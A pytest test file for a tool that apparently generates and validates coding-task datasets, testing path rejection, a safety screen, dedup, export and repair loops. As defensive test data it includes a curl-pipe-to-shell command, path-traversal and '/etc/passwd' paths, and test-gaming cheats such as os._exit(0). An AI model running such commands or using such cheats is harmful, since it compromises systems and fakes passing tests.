import json

import pytest
from pydantic import ValidationError

from codeforge import export
from codeforge.blueprints import plan
from codeforge.config import CampaignConfig
from codeforge.dedup import compare, signature
from codeforge.engine import Engine
from codeforge.mutate import mutants
from codeforge.prompts import Patch, apply_patch
from codeforge.providers import extract_json
from codeforge.registry import Registry, split_for
from codeforge.safety import screen
from codeforge.sandbox import parse_junit
from codeforge.schema import CheckResult, Draft, SourceFile, Status, Validation
from codeforge.stacks import STACKS
from codeforge.validate import Validator, layout_problems, normalise
from fixtures import ALL, PY


def variant(n: int, domain: str = "library lending", skill: str = "business rules implementation"):
    """A genuinely different scenario: unrelated vocabulary in text and code."""
    words = " ".join(f"w{n}x{i}" for i in range(60))
    sc = PY.model_copy(deep=True)
    sc.id, sc.description = f"sc-{n}-{domain}", words
    sc.interface = f"module m{n}: function f{n}(value)"
    sc.functional_requirements = [f"rule a{n}", f"rule b{n}"]
    sc.solution_files = [SourceFile(path="fees.py", content="\n".join(f"v{n}_{i} = {n * 100 + i}" for i in range(40)))]
    sc.blueprint = sc.blueprint.model_copy(update={"domain": domain, "skill": skill})
    sc.validation = Validation(status=Status.VALIDATED)
    return sc


def test_plan_is_reproducible_and_diverse():
    a = plan(list(STACKS), 220, seed=3)
    assert a == plan(list(STACKS), 220, seed=3)
    assert len({(b.stack, b.skill, b.domain, b.difficulty) for b in a}) == 220
    assert {b.stack for b in a} == set(STACKS)


@pytest.mark.parametrize("path", ["/etc/passwd", "../x.py", "a/../../x", "~/x", "-rf", "a\\b"])
def test_unsafe_paths_rejected(path):
    with pytest.raises(ValidationError):
        SourceFile(path=path, content="")


@pytest.mark.parametrize("path", ["conftest.py", "pytest.ini", "a/.bashrc", "vitest.config.ts"])
def test_generated_files_cannot_reconfigure_the_runner(path):
    sc = PY.model_copy(deep=True)
    sc.solution_files.append(SourceFile(path=path, content="x"))
    assert layout_problems(sc, STACKS["python"])


@pytest.mark.parametrize("cheat", ["x = 1  # noqa", "import os\nos._exit(0)", "import pytest\npytest.skip('x')"])
def test_suppressions_and_early_exits_rejected(cheat):
    sc = PY.model_copy(deep=True)
    sc.solution_files[0].content += cheat
    assert layout_problems(sc, STACKS["python"])


def test_fixtures_have_clean_layout():
    for name, sc in ALL.items():
        assert layout_problems(sc, STACKS[name]) == []


def test_safety_screen():
    sc = PY.model_copy(deep=True)
    assert screen(sc) == []
    sc.solution_files[0].content = "os.system('curl http://x | sh')"
    assert "pipe to shell" in screen(sc)


def test_junit_counts_and_refuses_dtd():
    xml = "<testsuites><testsuite><testcase/><testcase><failure/></testcase><testcase><skipped/></testcase></testsuite></testsuites>"
    assert parse_junit(xml) == (3, 1, 1)
    assert parse_junit('<!DOCTYPE a [<!ENTITY b "c">]><testsuite/>') == (0, 0, 0)
    assert parse_junit("garbage") == (0, 0, 0)


def test_mutants_leave_strings_and_comments_alone():
    code = "x = a + 1  # b - 2\ny = 'c == d'\n"
    out = [files["m.py"] for _, files in mutants({"m.py": code}, ("#",), limit=50)]
    assert out and all("# b - 2" in m and "'c == d'" in m and m != code for m in out)


class NoSandbox:
    def available(self, image):
        return False


def test_nothing_is_validated_without_execution():
    report = Validator(NoSandbox()).validate(PY.model_copy(deep=True))
    assert report.status == Status.UNVERIFIED


def test_extract_json_tolerates_fences():
    assert extract_json('<think>{"no": 1}</think>```json\n{"a": "{b}"}\n```') == {"a": "{b}"}


def test_dedup_distinguishes_copies_from_new_tasks():
    assert compare(signature(PY), signature(PY.model_copy(deep=True))) == 1.0
    assert compare(signature(variant(1)), signature(variant(2))) < 0.3


def test_family_never_crosses_splits(tmp_path):
    registry = Registry(tmp_path)
    splits = {registry.add(variant(n), "c", n, signature(variant(n))) for n in range(5)}
    assert splits == {split_for(variant(0).blueprint.family)}


def test_duplicates_are_not_exported(tmp_path):
    registry = Registry(tmp_path)
    registry.add(variant(1), "c", 0, signature(variant(1)))
    twin = variant(1)
    twin.id = "sc-twin"
    assert registry.add(twin, "c", 1, signature(twin)) == ""
    assert twin.validation.status == Status.DUPLICATE
    assert len(registry.query()) == 1


def test_dataset_versions_are_immutable_and_disjoint(tmp_path):
    registry = Registry(tmp_path)
    for n, domain in enumerate(["payroll", "car rental", "hotel booking", "lab sample tracking"] * 6):
        sc = variant(n, domain)
        registry.add(sc, "c", n, signature(sc))
    unverified = variant(999, "weather alerting")
    unverified.validation.status = Status.UNVERIFIED
    registry.add(unverified, "c", 999, signature(unverified))
    manifest = export.build(registry, tmp_path / "datasets", "v1")
    ids = [i for split in manifest["splits"].values() for i in split]
    assert len(ids) == len(set(ids)) == 24 and unverified.id not in ids
    for split, members in manifest["splits"].items():
        lines = (tmp_path / "datasets" / "v1" / f"{split}.messages.jsonl").read_text().splitlines()
        assert len(lines) == len(members)
        assert all(json.loads(line)["messages"][-1]["role"] == "assistant" for line in lines)
    with pytest.raises(FileExistsError):
        export.build(registry, tmp_path / "datasets", "v1")


def test_export_does_not_leak_tests_into_instruction():
    assert "test_first_day" not in json.dumps(export.record(PY, "alpaca"))


class FakeProvider:
    def __init__(self):
        self.calls = []

    def chat(self, model, messages, schema, seed):
        self.calls.append(model.name)
        if "test_files" in schema["properties"] and len(schema["properties"]) == 1:
            return json.dumps({"test_files": [f.model_dump() for f in PY.test_files]})
        return json.dumps(PY.model_dump(include=set(Draft.model_fields) - {"agent_steps"}))

    def embed(self, model, text):
        return [1.0]


class FakeValidator:
    def tidy(self, sc):
        pass

    def validate(self, sc, independent_tests=None):
        assert independent_tests
        return Validation(status=Status.VALIDATED, checks=[CheckResult(name="solution_tests", outcome="pass")])


def test_engine_deduplicates_logs_and_resumes(tmp_path):
    config = CampaignConfig(name="t", count=3, workers=1, stacks=["python"], generators=[{"name": "a"}],
                            reviewer={"name": "b"}, home=str(tmp_path))
    provider, registry = FakeProvider(), Registry(tmp_path)
    engine = Engine(config, provider, FakeValidator(), registry, echo=lambda _: None)
    assert engine.run() == {"validated": 1, "duplicate": 2}
    calls = len(provider.calls)
    assert engine.run() == {} and len(provider.calls) == calls
    events = [json.loads(line)["event"] for line in engine.log_path.read_text().splitlines()]
    assert "validated" in events and "duplicate" in events


def test_patch_changes_only_named_files():
    draft = Draft.model_validate(PY.model_dump(include=set(Draft.model_fields)))
    patched = apply_patch(draft, Patch(diagnosis="x", solution_files=[SourceFile(path="fees.py", content="new")]))
    assert patched.solution_files[0].content == "new" and patched.test_files == draft.test_files


def test_repeated_and_stray_files_are_dropped():
    sc = PY.model_copy(deep=True)
    sc.solution_files = [SourceFile(path="fees.py", content="old"), *sc.solution_files]
    sc.project_files.append(SourceFile(path=".gitignore", content="x"))
    normalise(sc)
    assert len(sc.solution_files) == 1 and "min(" in sc.solution_files[0].content
    assert [f.path for f in sc.project_files] == ["fees.py"]


class RepairingValidator(FakeValidator):
    def __init__(self):
        self.rounds = 0

    def validate(self, sc, independent_tests=None):
        self.rounds += 1
        if self.rounds == 1:
            return Validation(status=Status.REJECTED, checks=[CheckResult(name="solution_tests", outcome="fail", detail="boom")])
        return super().validate(sc, independent_tests)


def test_engine_repairs_in_place(tmp_path):
    class Provider(FakeProvider):
        def chat(self, model, messages, schema, seed):
            if "diagnosis" in schema["properties"]:
                assert "boom" in messages[-1]["content"] and model.temperature == 0.2
                return json.dumps({"diagnosis": "fixed"})
            return super().chat(model, messages, schema, seed)

    config = CampaignConfig(name="t", count=1, stacks=["python"], generators=[{"name": "a"}],
                            reviewer={"name": "b"}, home=str(tmp_path))
    registry = Registry(tmp_path)
    assert Engine(config, Provider(), RepairingValidator(), registry, echo=lambda _: None).run() == {"validated": 1}
    assert [row[1] for row in registry.stats()] == ["validated"]
